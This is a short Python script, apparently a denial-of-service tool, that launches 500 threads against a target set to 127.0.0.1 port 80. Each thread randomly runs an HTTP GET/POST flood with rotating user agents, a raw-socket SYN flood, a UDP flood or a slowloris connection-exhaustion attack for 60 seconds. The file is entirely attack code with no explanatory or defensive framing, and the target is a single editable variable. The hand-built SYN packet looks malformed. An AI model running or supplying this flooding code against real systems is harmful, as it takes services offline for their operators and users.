import socket
import threading
import random
import time
import requests
from concurrent.futures import ThreadPoolExecutor

target_ip = "127.0.0.1"
target_port = 80
threads = 500
duration = 60

def http_flood():
    url = f"http://{target_ip}:{target_port}/"
    headers = {
        'User-Agent': random.choice([
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15',
            'Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36'
        ]),
        'Accept': '*/*',
        'Connection': 'keep-alive'
    }
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            if random.choice([True, False]):
                requests.get(url, headers=headers, timeout=1)
            else:
                requests.post(url, data={'x': random.randint(1,9999)}, headers=headers, timeout=1)
        except:
            pass

def syn_flood():
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            src_port = random.randint(1024, 65535)
            packet = (
                b'\x45\x00\x00\x28' +
                random.randbytes(20) +
                b'\x02\x00' + src_port.to_bytes(2, 'big') +
                target_port.to_bytes(2, 'big') +
                b'\x00\x00\x00\x00\x00\x00\x00\x00\x50\x02\x20\x00\x00\x00\x00\x00'
            )
            sock.sendto(packet, (target_ip, 0))
        except:
            pass

def udp_flood():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    data = random.randbytes(1024)
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            sock.sendto(data, (target_ip, target_port))
        except:
            pass

def slowloris():
    sockets_list = []
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((target_ip, target_port))
            s.send(f"GET /?{random.randint(0, 9999)} HTTP/1.1\r\n".encode())
            s.send(f"Host: {target_ip}\r\n".encode())
            s.send("User-Agent: Mozilla/5.0\r\n".encode())
            s.send("Accept-language: en-US,en\r\n".encode())
            sockets_list.append(s)
        except:
            pass

methods = [http_flood, syn_flood, udp_flood, slowloris]

with ThreadPoolExecutor(max_workers=threads) as executor:
    for _ in range(threads):
        executor.submit(random.choice(methods))
